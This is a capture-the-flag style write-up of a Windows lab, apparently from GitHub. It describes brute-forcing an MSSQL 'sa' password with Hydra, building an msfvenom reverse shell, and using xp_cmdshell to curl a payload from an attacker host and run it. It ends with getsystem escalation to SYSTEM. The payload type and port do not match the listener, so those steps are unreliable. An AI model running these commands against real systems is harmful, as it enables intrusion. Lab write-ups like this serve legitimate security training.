# SINK – Cybersecurity Lab

##  Overview

Sink is a hands-on Windows penetration testing lab focused on network enumeration, MSSQL service analysis, password auditing, database authentication, remote code execution, Windows privilege enumeration, and privilege escalation through SeImpersonatePrivilege.

The objective was to identify exposed Windows services, discover the MSSQL service running on port 1433, perform password auditing against the SQL Server administrator account using Hydra, obtain valid MSSQL credentials, access the database using Impacket, execute operating system commands through the `xp_cmdshell` procedure, establish a Meterpreter session, identify SeImpersonatePrivilege, escalate privileges using Named Pipe Impersonation, and obtain NT AUTHORITY\SYSTEM access.

##  Objectives

- Identify open ports and running services.
- Perform full TCP port scanning using Nmap.
- Identify exposed Windows services.
- Discover the MSSQL service running on port 1433.
- Identify the default MSSQL administrator account.
- Perform MSSQL password auditing using Hydra.
- Discover valid MSSQL credentials.
- Authenticate to Microsoft SQL Server using Impacket.
- Enumerate available databases.
- Investigate SQL Server command execution capabilities.
- Generate a Windows reverse-shell executable using MSFvenom.
- Host the payload using a Python HTTP server.
- Download the payload onto the target using SQL `xp_cmdshell`.
- Execute the downloaded payload.
- Establish a Meterpreter session.
- Identify the MSSQL service account.
- Enumerate Windows system information.
- Identify SeImpersonatePrivilege.
- Investigate Windows privilege escalation opportunities.
- Perform privilege escalation using Meterpreter getsystem.
- Obtain NT AUTHORITY\SYSTEM access.
- Navigate to the Administrator desktop.
- Retrieve the final flag.

##  Lab Information

| Detail | Information |
|---|---|
| Machine Name | Sink |
| Hostname | SINK |
| Target IP | 10.0.0.108 |
| Operating System | Windows Server 2019 |
| Domain | N/A |
| Initial Credentials | sa:Passw0rd! |
| Database Service | Microsoft SQL Server |
| SQL Server Version | SQL Server 2016 SP2 |
| SQL Server Instance | SINK\SQLEXPRESS |
| SQL Server Build | 13.0.5026 |
| MSSQL Port | 1433 |
| SMB Ports | 139, 445 |
| MSRPC Port | 135 |
| WinRM Port | 5985 |
| Additional Services | WSDAPI, WSMAN |
| Initial Access | MSSQL Authentication |
| SQL Account | sa |
| Remote Code Execution | xp_cmdshell |
| Initial Shell | Meterpreter |
| Initial Shell User | NT Service\MSSQL$SQLEXPRESS |
| Privilege | SeImpersonatePrivilege |
| Privilege Escalation | Named Pipe Impersonation |
| Final Access | NT AUTHORITY\SYSTEM |
| Final Flag Location | Administrator Desktop |
| Final Flag | 967e60f951df6fe4c036e9fca9987494 |

##  Tools Used

- Nmap – Network and port scanning
- Hydra – MSSQL password auditing
- RockYou Wordlist – Password auditing
- Impacket MSSQL Client – SQL Server authentication
- Microsoft SQL Server – Database enumeration
- SQL xp_cmdshell – Operating system command execution
- MSFvenom – Windows payload generation
- Python HTTP Server – Payload hosting
- Curl – Payload downloading
- Metasploit Framework – Reverse connection handling
- Multi/Handler – Meterpreter session establishment
- Meterpreter – Remote Windows shell
- winPEAS – Windows privilege enumeration
- getuid – User identity enumeration
- getprivs – Windows privilege enumeration
- getsystem – Privilege escalation
- Windows CMD – System and file enumeration

##  Methodology

### 1. Network Enumeration – Nmap

Started with a full TCP port scan against the target to identify open ports and running services.

nmap -p- 10.0.0.108

<img width="660" height="470" alt="Screenshot 2026-11-30 210833" src="https://github.com/user-attachments/assets/110452d6-8889-4a58-beee-703cc9642492" />

The scan identified several open ports:

| Port | Service |
|---|---|
| 135 | MSRPC |
| 139 | NetBIOS-SSN |
| 445 | Microsoft-DS (SMB) |
| 1433 | MS-SQL-S |
| 5357 | WSDAPI |
| 5985 | WSMAN |
| 47001 | WinRM |

Additional high-numbered ports were also identified.

Important findings:

- The target was identified as a Windows machine.
- MSSQL was accessible on port 1433.
- SMB services were running on ports 139 and 445.
- WinRM was accessible on port 5985.
- MSSQL was selected as the primary entry point for further investigation.

### 2. MSSQL Service Analysis

Investigated the Microsoft SQL Server service running on port 1433.

Before performing authentication testing, researched the default administrative account used by Microsoft SQL Server.

Identified:

Username: sa
Full Form: System Administrator

<img width="1198" height="479" alt="Screenshot 2026-12-16 111118" src="https://github.com/user-attachments/assets/f86f4124-5cf7-486c-b49a-5e97c4cace9f" />

The `sa` account is the built-in SQL Server administrative account.

It was selected as the username for password auditing.

### 3. MSSQL Password Auditing – Hydra

Used Hydra to perform password auditing against the MSSQL service.

The RockYou wordlist was used to test possible passwords for the `sa` account.

Executed:

hydra -l sa -P /usr/share/wordlists/rockyou.txt 1433 -V mssql://10.0.0.108

<img width="1280" height="640" alt="Screenshot 2026-12-07 195723" src="https://github.com/user-attachments/assets/62f1b17b-ac2d-4133-a4cd-0dfaf35ec758" />

The attack tested password combinations against the SQL Server authentication service.

<img width="1026" height="626" alt="Screenshot 2026-12-07 195643" src="https://github.com/user-attachments/assets/c921c6d2-4edb-40d2-959d-c57e457040cd" />

Finding:

Hydra successfully identified valid credentials:


Username: sa
Password: Passw0rd!


The recovered credentials provided administrative authentication to the MSSQL service.

### 4. MSSQL Authentication – Impacket

Used the Impacket MSSQL client to connect to the target database using the recovered credentials.

Executed:

impacket-mssqlclient sa:'Passw0rd!'@10.0.0.108

<img width="770" height="440" alt="Screenshot 2026-12-07 200318" src="https://github.com/user-attachments/assets/9af7dfe2-34f5-4a0d-812d-5c83bead42f7" />

Finding:

- Successfully authenticated to Microsoft SQL Server.
- Identified the SQL Server instance as `SINK\SQLEXPRESS`.
- Confirmed Microsoft SQL Server 2016 SP2.
- Successfully accessed the master database.

The SQL Server connection was established successfully.

### 5. Database Enumeration

After authentication, investigated the available databases.

Executed:

SELECT name FROM sys.databases;

The database enumeration identified:

| Database |
|---|
| master |
| tempdb |
| model |
| msdb |

These are the standard SQL Server system databases.

The successful authentication confirmed that the `sa` account had administrative database access.

### 6. Remote Code Execution Preparation – MSFvenom

To obtain operating system access through the SQL Server service, prepared a Windows reverse-shell executable.

Used MSFvenom to generate the payload:

msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.0.0.71 LPORT=9999 -f exe -o wi.exe

<img width="1334" height="394" alt="Screenshot 2026-12-08 195154" src="https://github.com/user-attachments/assets/65dbabab-a268-4455-8a62-f53eedc9b789" />

Payload information:

| Parameter | Value |
|---|---|
| Payload Format | Windows EXE |
| Architecture | x64 |
| LHOST | 10.0.0.71 |
| LPORT | 9999 |
| Output File | wi.exe |

The generated executable was saved as:

wi.exe

### 7. Payload Hosting – Python HTTP Server

Started a Python HTTP server on the attacking Kali machine to host the generated executable.

Executed:

python -m http.server 80

The HTTP server was made available at:

http://10.0.0.71:80

The Windows target would use this server to download the generated executable.

### 8. Remote Command Execution – SQL xp_cmdshell

Returned to the Impacket MSSQL client session.

Used the SQL Server `xp_cmdshell` procedure to execute Windows operating system commands.

First, instructed the target to download the payload using Curl:

EXEC xp_cmdshell 'curl.exe -L http://10.0.0.71/wi.exe -o C:\Windows\Tasks\wi.exe';

<img width="1764" height="286" alt="Screenshot 2026-12-08 195208" src="https://github.com/user-attachments/assets/e1b9859f-7409-49ff-abe0-c6e2ef6c3bcc" />

The executable was saved to:

C:\Windows\Tasks\wi.exe

Next, executed the downloaded payload through `xp_cmdshell`:

EXEC xp_cmdshell 'C:\Windows\Tasks\wi.exe';

Finding:

- Successfully used SQL Server command execution functionality.
- Downloaded the Windows executable onto the target.
- Executed the payload through the SQL Server service context.

This provided the execution mechanism required to establish remote access.

### 9. Meterpreter Listener Configuration – Metasploit

Started the Metasploit Framework:

msfconsole

Selected the multi-handler module:

use exploit/multi/handler

<img width="1558" height="606" alt="Screenshot 2026-12-08 205559" src="https://github.com/user-attachments/assets/051f6aff-6590-408d-9885-624f4b3ffc98" />

Configured the Meterpreter reverse TCP payload:

set payload windows/x64/meterpreter/reverse_tcp

Configured the listening address:

set LHOST 10.0.0.71

Configured the listening port:

set LPORT 4444

Started the listener:

run

Finding:

- The target connected back to the attacking machine.
- A Meterpreter session was successfully established.
- Remote Windows command execution was achieved.

### 10. Initial User Enumeration – getuid

After establishing the Meterpreter session, identified the current user context.

Executed:

getuid

Output:

NT Service\MSSQL$SQLEXPRESS

Finding:

The Meterpreter session was running under the Microsoft SQL Server service account.

This indicated that the initial shell had limited privileges compared with the Windows SYSTEM account.

### 11. Windows Privilege Escalation Enumeration

Investigated the target's Windows security configuration.

The report documents downloading `winPEASany.exe` as a Windows privilege-enumeration step.

The tool was used to investigate potential privilege escalation opportunities.

The Meterpreter session was also used to inspect the available Windows security privileges.

### 12. Privilege Escalation – SeImpersonatePrivilege

Investigated the available privilege escalation techniques.

The SQL Server service account context provided an opportunity to investigate token impersonation vulnerabilities.

The relevant Windows privilege was:

SeImpersonatePrivilege

This privilege can allow a process to impersonate another security token under appropriate conditions.

It is particularly important when investigating Windows privilege escalation through named pipe impersonation.

### 13. Privilege Escalation – Meterpreter getsystem

Used Meterpreter's built-in privilege escalation functionality.

Executed:

getsystem

<img width="1546" height="598" alt="Screenshot 2026-12-08 204515" src="https://github.com/user-attachments/assets/f16adecf-45c5-437c-a904-0946761a6924" />

Finding:

Meterpreter successfully escalated privileges using:

Technique 5 – Named Pipe Impersonation (PrintSpooler variant)

The privilege escalation succeeded without requiring a separate kernel exploit.

### 14. SYSTEM Access Verification

Verified the current user identity after privilege escalation:

getuid

Output:

Server username: NT AUTHORITY\SYSTEM

Successfully obtained the highest local Windows security context.

This confirmed complete administrative control over the target machine.

## POST-EXPLOITATION

### 15. Administrator Desktop Enumeration

Navigated to the Administrator desktop through the Meterpreter session:

cd Desktop

Listed the available files:

ls

Discovered the following flag file:

flag.txt.txt

Important observation:

The flag file had a double extension.

The filename was:

flag.txt.txt

### 16. Final Flag Discovery

Read the final flag using Meterpreter:

cat flag.txt.txt

<img width="1394" height="456" alt="Screenshot 2026-12-08 204423" src="https://github.com/user-attachments/assets/1020da4b-2524-49b3-81a9-32920b78609c" />

**Final Flag:**

967e60f951df6fe4c036e9fca9987494

The final flag was successfully retrieved from the Administrator desktop.

##  Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Windows Service Enumeration
- MSSQL Service Identification
- SQL Server Authentication
- Default Administrative Account Analysis
- Hydra
- Password Auditing
- RockYou Wordlist
- Impacket MSSQL Client
- Database Enumeration
- SQL Query Execution
- xp_cmdshell Analysis
- Remote Command Execution
- MSFvenom
- Windows Payload Generation
- Python HTTP Server
- Curl
- Metasploit Framework
- Multi/Handler Configuration
- Meterpreter Session Management
- Windows System Enumeration
- Windows Service Account Analysis
- winPEAS
- SeImpersonatePrivilege Analysis
- Named Pipe Impersonation
- Meterpreter getsystem
- Windows Privilege Escalation
- NT AUTHORITY\SYSTEM Access
- Windows Post-Exploitation
- Security Documentation

##  Security Findings

| Finding | Security Impact |
|---|---|
| Exposed MSSQL service | Allows external SQL Server authentication attempts. |
| Weak MSSQL sa password | May allow unauthorized administrative database access. |
| Excessive MSSQL administrative privileges | May provide control over database server functionality. |
| xp_cmdshell execution enabled | Can allow operating system command execution through SQL Server. |
| SQL Server service account privileges | May provide opportunities for local privilege escalation. |
| SeImpersonatePrivilege enabled | Can provide a potential privilege escalation opportunity through token impersonation. |
| Successful Named Pipe Impersonation | Allows escalation to NT AUTHORITY\SYSTEM in this lab. |
